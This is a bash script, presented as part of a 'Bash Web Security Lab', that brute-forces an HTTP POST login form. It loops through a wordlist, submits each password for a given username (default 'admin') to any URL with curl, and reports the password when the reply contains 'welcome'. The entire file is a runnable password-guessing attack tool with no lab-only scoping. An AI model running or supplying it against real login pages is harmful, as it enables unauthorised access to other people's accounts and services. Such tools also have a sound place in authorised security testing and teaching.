#!/usr/bin/env bash

# ==========================================================
# PROJECT : Bash Web Security Lab
# Author: S4m1X
# VERSION : 1.2.0
# DESCRIPTION: HTTP POST login brute-force tester with cURL
# ==========================================================

set -uo pipefail

TARGET="${1:?Usage: $0 <URL> <USERNAME> <WORDLIST>}"
USERNAME="${2:-admin}"
WORDLIST="${3:?Usage: $0 <URL> <USERNAME> <WORDLIST>}"

if [[ ! -r "$WORDLIST" ]]; then
    echo "Wordlist introuvable: $WORDLIST"
    exit 1
fi

while IFS= read -r pass || [[ -n "$pass" ]]; do
    pass="${pass%$'\r'}"
    [[ -z "$pass" ]] && continue

    echo "[*] Test: $pass"

    response=$(curl -s -L -b "" -X POST \
        --data-urlencode "username=$USERNAME" \
        --data-urlencode "password=$pass" \
        "$TARGET")

    if grep -qi "welcome" <<< "$response"; then
        echo "[+] SUCCESS: $pass"
        exit 0
    fi
done < "$WORDLIST"

echo "[-] Aucun mot de passe trouvé."
exit 1
